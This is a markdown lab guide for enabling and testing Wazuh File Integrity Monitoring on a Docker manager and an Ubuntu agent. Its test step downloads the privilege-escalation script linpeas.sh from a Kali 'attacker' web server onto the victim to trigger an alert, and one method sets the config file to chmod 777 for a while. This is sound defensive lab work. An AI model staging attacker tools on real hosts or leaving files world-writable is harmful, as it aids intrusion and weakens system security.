# File Integrity Monitoring — Wazuh–Suricata–SIEM Lab

**Purpose.** Document the steps I used to enable and test File Integrity Monitoring (FIM) with Wazuh manager (Docker) and the Ubuntu agent. Clean, repeatable steps and quick troubleshooting.

---

## Short summary

Enable `syscheck` on the Wazuh manager, add directories to monitor, push the config back into the manager container, restart the manager, and ensure the agent is configured to report FIM changes (realtime checks). Then test by adding/deleting a file on the agent and verify alerts in Wazuh dashboard.

---

## Prereqs

* Wazuh manager running in Docker (container name in my lab: `single-node-wazuh.manager-1`).
* Ubuntu victim container with `wazuh-agent` installed and connected.
* `docker` access on the host.

---

## How I edited the manager config (3 ways)

There are three practical ways to edit `/var/ossec/etc/ossec.conf` on the manager container. Pick one you can do:

1. **Edit directly inside the container** (if editor available).
2. **Copy file out, edit on host, copy back** (works always).
3. **Use Wazuh Dashboard -> Server Management -> Settings -> Edit Configuration** (web UI).

I used method (3) because the manager didn't have editors installed and the cp gave me API errors.

To know the ID of your container:

```bash
docker ps
```

![alt text](image.png)

---

### 1. Edit directly inside the container

```bash
docker exec -it single-node-wazuh.manager-1 bash
vim or nano /var/ossec/etc/ossec.conf
```

In `<global>` set logging to yes:

```xml
<logall>yes</logall>
<logall_json>yes</logall_json>
```

When done:

```bash
exit
```

---

### 2. Copy file out, edit on host, copy back

**List running containers & find manager container ID:**

```bash
docker ps
# example: 408202a0bde2 or name single-node-wazuh.manager-1
```

**Copy manager config to host:**

```bash
docker cp single-node-wazuh.manager-1:/var/ossec/etc/ossec.conf ./ossec.conf
```

Edit with your editor (`nano`, `gedit`, etc.) and modify:

```xml
<logall>yes</logall>
<logall_json>yes</logall_json>
```

**Copy edited config back:**

```bash
docker cp ./ossec.conf single-node-wazuh.manager-1:/var/ossec/etc/ossec.conf
```

**Restart manager:**

```bash
docker restart single-node-wazuh.manager-1
```

---

### 3. Use Wazuh Dashboard (web UI)

If you prefer GUI editing:

```bash
docker exec -it single-node-wazuh.manager-1 bash
cd /var/ossec/etc
chmod 777 ossec.conf
```

Then open the Wazuh web UI → **Server Management → Settings → Edit Configuration**.

![alt text](image-1.png)
![alt text](image-2.png)
![alt text](image-3.png)

Set:

```xml
<logall>yes</logall>
<logall_json>yes</logall_json>
```

Click **Save** and restart the Manager.

**Reset permissions:**

```bash
docker exec -it single-node-wazuh.manager-1 bash
cd /var/ossec/etc
chmod 644 ossec.conf
```

---

## Edit `ossec.conf` on Ubuntu agent

Ensure syscheck is enabled and set directories to monitor:

```bash
sudo nano /var/ossec/etc/ossec.conf
```

```xml
<!-- File integrity monitoring -->
<syscheck>
  <disabled>no</disabled>
  <directories check_all="yes" report_changes="yes" realtime="yes">/root</directories>
  <directories>/etc,/usr/bin,/usr/sbin</directories>
  <directories>/bin,/sbin,/boot,/tmp</directories>
</syscheck>
```

Restart agent:

```bash
sudo systemctl restart wazuh-agent
# if systemd not present, run agent binary manually
```

---

## Test — add and remove a file (linpeas example)

On **Kali host (attacker)**:

```bash
python3 -m http.server 8080 -b 192.168.1.8
```

On **Ubuntu agent (victim)**:

```bash
wget http://192.168.1.8:8080/linpeas.sh -O /root/linpeas.sh
```

Expected: Wazuh triggers a FIM alert for `/root/linpeas.sh` being added.

Delete file to test removal:

```bash
rm /root/linpeas.sh
```

Expected: FIM `deleted file` alert.

---

## Where to check alerts

In Wazuh Dashboard → **Discover / Alerts**:
![alt text](image-4.png)
Two new alerts appear:
![alt text](image-5.png)
Shows new file added under `/root` (based on rule `<directories check_all="yes" report_changes="yes" realtime="yes">/root</directories>`).
![alt text](image-6.png)
Same for deletion:
![alt text](image-7.png)

Look for rule messages like **"added file"** or **"removed file"**.

---

## Quick troubleshooting

* **No alert after file creation:** Ensure agent is online and `/root` monitored. Check agent logs for `syscheck` errors.
* **Config not applied:** Confirm correct `ossec.conf` copied to the right container and manager restarted.
* **API problem:** Likely due to wrong permissions on `ossec.conf`. Fix with:

```bash
chmod 644 /var/ossec/etc/ossec.conf
```
